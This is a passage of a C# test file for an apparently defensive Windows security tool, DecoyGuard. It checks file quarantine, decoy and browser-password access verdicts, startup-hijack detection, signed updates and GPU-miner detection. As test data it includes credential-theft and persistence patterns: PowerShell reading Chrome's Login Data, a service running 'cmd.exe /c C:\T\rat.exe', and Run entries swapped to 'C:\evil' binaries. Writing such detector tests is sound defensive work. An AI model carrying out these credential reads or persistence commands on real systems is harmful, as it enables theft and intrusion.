        try {
            string vault = Path.Combine(qRoot, "Vault");
            string sample = Path.Combine(qRoot, "dummy.exe");
            Directory.CreateDirectory(qRoot);
            byte[] payload = new byte[512];
            payload[0] = (byte)'M';
            payload[1] = (byte)'Z';
            for (int i = 2; i < payload.Length; i++) payload[i] = (byte)(i % 251);
            File.WriteAllBytes(sample, payload);
            string origHash = Win.Sha256(sample);

            QuarantineItem qi = Win.QuarantineFile(sample, vault, "Unit test");
            byte[] vaultBytes = File.ReadAllBytes(qi.VaultFile);
            bool neutralized = (vaultBytes[0] != (byte)'M' && vaultBytes[1] != (byte)'Z');
            Check("QuarantineFile deletes original and neutralizes header", !File.Exists(sample) && neutralized);
            Check("ListQuarantine finds newly quarantined item", Win.ListQuarantine(vault).Any(x => x.Id == qi.Id));

            Win.RestoreQuarantine(qi);
            string restoredHash = Win.Sha256(sample);
            Check("RestoreQuarantine restores exact SHA-256 and cleans vault", File.Exists(sample) && restoredHash == origHash && !File.Exists(qi.VaultFile) && !File.Exists(qi.MetaFile), restoredHash);

            string noteId = Win.Identity(notepad);
            Check("Win.Identity pins CatalogSigned file by signer", noteId.StartsWith("signer:", StringComparison.Ordinal) && noteId.Length > 7, noteId);
            string sampleId = Win.Identity(sample);
            Check("Win.Identity pins unsigned file by SHA-256", sampleId.StartsWith("sha256:", StringComparison.Ordinal) && Logic.IsValidSha256(sampleId.Substring(7)), sampleId);
        } finally {
            try { if (Directory.Exists(qRoot)) Directory.Delete(qRoot, true); } catch { }
        }
    }

    // Rules added in 3.4
    static void RunSafeRuleTests(Folders f) {
        var decoys = new List<string> { @"C:\Users\Alice\Documents\d.txt" };
        var login = new BrowserWatch { Path = @"C:\Users\Alice\AppData\Local\Google\Chrome\User Data\Default\Login Data", Family = "chrome" };
        Func<string, string, SigInfo, Verdict> D = (file, prog, sig) => Logic.Decide(new FileAccessEvent { File = file, ProgramPath = prog, Pid = 9, AccessMask = "0x1" }, decoys, new[] { login }, new string[0], sig, true, 1, f);
        string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        Check("Unknown program is frozen without waiting for its signature", D(login.Path, @"C:\T\a.exe", Logic.BestCaseSig) == Verdict.Ask);
        var none = new SigInfo { Status = SigStatus.Unsigned };
        Func<string, SigInfo> By = n => new SigInfo { Status = SigStatus.Valid, Publisher = n };
        Check("Firefox importing Chrome passwords is asked about, not killed", D(login.Path, @"C:\Program Files\Mozilla Firefox\firefox.exe", By("Mozilla Corporation")) == Verdict.Ask);
        Check("Signed code search in a decoy folder is asked about", D(decoys[0], @"C:\Users\Alice\AppData\Local\Programs\Microsoft VS Code\rg.exe", By("Microsoft Corporation")) == Verdict.Ask);
        Check("Unsigned, revoked and tampered programs are still stopped", new[] { SigStatus.Unsigned, SigStatus.Revoked, SigStatus.Invalid }.All(x => D(login.Path, @"C:\T\a.exe", new SigInfo { Status = x, Publisher = "X" }) == Verdict.Stop));
        Check("PowerShell and other Windows tools are still stopped", D(login.Path, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", By("Microsoft Windows")) == Verdict.Stop && D(login.Path, @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", By("Microsoft Corporation")) == Verdict.Stop);
        Check("Alert only never asks", Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\T\a.exe", Pid = 9 }, decoys, null, null, By("X"), false, 1, f) == Verdict.Alert);

        // Defender exclusions
        var seen = new List<string>();
        bool baseline = false;
        Check("First look only records", Logic.TakeNew(new string[0], seen, ref baseline).Count == 0 && baseline);
        Check("The very first exclusion is reported", Logic.TakeNew(new[] { "Path|C:\\Users\\Alice\\Downloads" }, seen, ref baseline).Count == 1);
        Check("It is reported once", Logic.TakeNew(new[] { "path|c:\\users\\alice\\downloads" }, seen, ref baseline).Count == 0);
        Logic.TakeNew(new string[0], seen, ref baseline);
        Check("Removed and added again is reported again", Logic.TakeNew(new[] { "Path|C:\\Users\\Alice\\Downloads" }, seen, ref baseline).Count == 1);

        // Hijacked Run entries
        Func<string, StartupItem> Run = c => new StartupItem { Kind = "Run", Hive = "HKCU", Where = "User registry", Name = "Discord", ValueName = "Discord", Command = c, TargetPath = Logic.ProgramFromCommand(c) };
        var runKnown = new[] { Logic.DeepKey(Run("C:\\App\\1.0\\Discord.exe --start")) };
        Check("Unchanged Run entry is quiet", !Logic.IsNewStartup(Run("C:\\App\\1.0\\Discord.exe --start"), runKnown, p => false, true));
        Check("Signed update of the same app is quiet", !Logic.IsNewStartup(Run("C:\\App\\1.1\\Discord.exe --start"), runKnown, p => true, true));
        Check("Unsigned swap in a Run entry alerts", Logic.IsNewStartup(Run("C:\\evil\\Discord.exe"), runKnown, p => false, true));
        Check("Run entry that now starts another signed program alerts", Logic.IsNewStartup(Run("C:\\evil\\anydesk.exe"), runKnown, p => true, true));
        Check("Chrome is never stopped before its signature is checked", D(login.Path, chrome, Logic.BestCaseSig) == Verdict.Ignore);
        Check("Chrome's path without a signature is stopped", D(login.Path, chrome, null) == Verdict.Stop);
        Check("Admin-only folders", Logic.IsAdminOnlyFolder(chrome, f) && !Logic.IsAdminOnlyFolder(@"C:\Users\Alice\x.exe", f));
        Check("Defender and DecoyGuard count as protection", Logic.IsProtection(@"C:\ProgramData\Microsoft\Windows Defender\Platform\4.1\MsMpEng.exe", f) && Logic.IsProtection(@"C:\Program Files\DecoyGuard\DecoyGuard.exe", f) && !Logic.IsProtection(chrome, f));
        Check("Windows' own services are hidden, others shown", !Logic.ShowService(@"C:\Windows\System32\a.dll", "a", f) && Logic.ShowService(@"C:\T\a.exe", "a", f) && Logic.ShowService(@"C:\Windows\Temp\a.exe", "a", f));
        Check("Services running cmd or powershell are shown", Logic.ShowService(@"C:\Windows\System32\cmd.exe", @"C:\Windows\System32\cmd.exe /c C:\T\rat.exe", f) && Logic.ShowService(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -File x.ps1", f));

        var task = new StartupItem { Kind = "ScheduledTask", Name = "Upd", Command = @"C:\v2.exe", TargetPath = @"C:\v2.exe" };
        var old = new StartupItem { Kind = "ScheduledTask", Name = "Upd", Command = @"C:\v1.exe", TargetPath = @"C:\v1.exe" };
        var known = new[] { Logic.DeepKey(old) };
        Check("Signed update of a known task is quiet", !Logic.IsNewStartup(task, known, p => true));
        Check("Unsigned swap in a known task alerts", Logic.IsNewStartup(task, known, p => false));
        Check("New task alerts", Logic.IsNewStartup(task, new string[0], p => true));
        var script = new StartupItem { Kind = "ScheduledTask", Name = "Upd", Command = "powershell.exe -File x.ps1", TargetPath = "powershell.exe" };
        Check("Known task turned into a script alerts", Logic.IsNewStartup(script, known, p => true));
        var taskUpper = new StartupItem { Kind = "ScheduledTask", Name = "Upd", Command = @"c:\v1.exe", TargetPath = @"c:\v1.exe" };
        Check("Known task with different path casing is quiet", !Logic.IsNewStartup(taskUpper, known, p => false));

        using (var rsa = new System.Security.Cryptography.RSACryptoServiceProvider(2048)) using (var other = new System.Security.Cryptography.RSACryptoServiceProvider(2048)) {
            rsa.PersistKeyInCsp = other.PersistKeyInCsp = false;
            byte[] data = { 1, 2, 3 }, sig = rsa.SignData(data, "SHA256");
            string pub = rsa.ToXmlString(false);
            Check("Signed update accepted", Logic.VerifyUpdate(data, sig, pub));
            Check("Changed update refused", !Logic.VerifyUpdate(new byte[] { 1, 2, 4 }, sig, pub));
            Check("Other key refused", !Logic.VerifyUpdate(data, other.SignData(data, "SHA256"), pub));
            Check("Missing key or signature refused", !Logic.VerifyUpdate(data, sig, "") && !Logic.VerifyUpdate(data, null, pub));
        }
        string ghJson = "{\"tag_name\":\"v9.0.0\",\"body\":\"x\",\"assets\":[{\"name\":\"DecoyGuard.exe.sig\",\"browser_download_url\":\"https://github.com/o/r/releases/download/v9/DecoyGuard.exe.sig\"},{\"name\":\"DecoyGuard.exe\",\"browser_download_url\":\"https://github.com/o/r/releases/download/v9/DecoyGuard.exe\"}]}";
        ReleaseInfo rel = Logic.ParseGitHubRelease(ghJson, "3.4.0.0", "o", "r");
        Check("Release signature is found", rel != null && rel.SignatureUrl.EndsWith(".exe.sig") && rel.DownloadUrl.EndsWith(".exe"));

        int pid;
        Check("GPU counter name", Logic.ParseGpuName("pid_1234_luid_0x0_0x1_phys_0_eng_3_engtype_3D", out pid) && pid == 1234 && !Logic.ParseGpuName("_Total", out pid));
        Check("GPU counter ignores video playback and copy engines",
            Logic.ParseGpuName("pid_1234_luid_0x0_0x1_phys_0_eng_3_engtype_Compute_0", out pid) && pid == 1234
            && !Logic.ParseGpuName("pid_1234_luid_0x0_0x1_phys_0_eng_1_engtype_VideoDecode", out pid)
            && !Logic.ParseGpuName("pid_1234_luid_0x0_0x1_phys_0_eng_2_engtype_VideoProcessing", out pid)
            && !Logic.ParseGpuName("pid_1234_luid_0x0_0x1_phys_0_eng_4_engtype_Copy", out pid));
        var use = Logic.Usage(new List<ProcUse> { new ProcUse { Pid = 1, Name = "a", Path = "P", Start = 5 }, new ProcUse { Pid = 2, Name = "a", Path = "p", Start = 5 }, new ProcUse { Pid = 3, Name = "r", Start = 1 } },
            new List<ProcUse> { new ProcUse { Pid = 1, Name = "a", Path = "P", Start = 5, CpuTicks = 200 }, new ProcUse { Pid = 2, Name = "a", Path = "p", Start = 5, CpuTicks = 100 }, new ProcUse { Pid = 3, Name = "r", Start = 9, CpuTicks = 900 } }, 100, 4, new Dictionary<int, double> { { 2, 90 } });
        Check("CPU use adds copies and ignores reused numbers", use.First(x => x.Name == "a").Cpu == 75 && use.First(x => x.Name == "a").Pid == 2 && use.First(x => x.Name == "r").Cpu == 0);
        Func<double, UseRow[]> S = g => new[] { new UseRow { Name = "m", Path = "M", Gpu = g } };
        var bt = new BusyTracker();
        int at = 0;
        for (int i = 1; i <= 25 && at == 0; i++) if (bt.Add(S(i % 6 == 0 ? 0 : 88)).Count > 0) at = i;
        Check("Steady GPU miner found after about 10 minutes", at == 19, "sample " + at);
        bt = new BusyTracker();
        at = 0;
        for (int i = 1; i <= 200; i++) if (bt.Add(S(i % 2 == 0 ? 88 : 0)).Count > 0) at = i;
        Check("On-and-off work is not reported", at == 0);
        var pr = new UseRow { Name = "p", Path = @"C:\Program Files\Adobe\x.exe" };
        Check("Only signed Adobe apps are expected to be busy", Logic.BusyExpected(pr, "Adobe Inc.", f) && !Logic.BusyExpected(pr, null, f));
    }

    static int Main() {
        try {
            RunPureLogicTests();
            RunWindowsSmokeTests();
        } catch (Exception x) {
            failed++;
            Console.WriteLine("UNHANDLED EXCEPTION: " + x);
        }
        Console.WriteLine();
        Console.WriteLine("Summary: " + passed + " passed, " + failed + " failed.");
        return failed == 0 ? 0 : 1;
    }
}
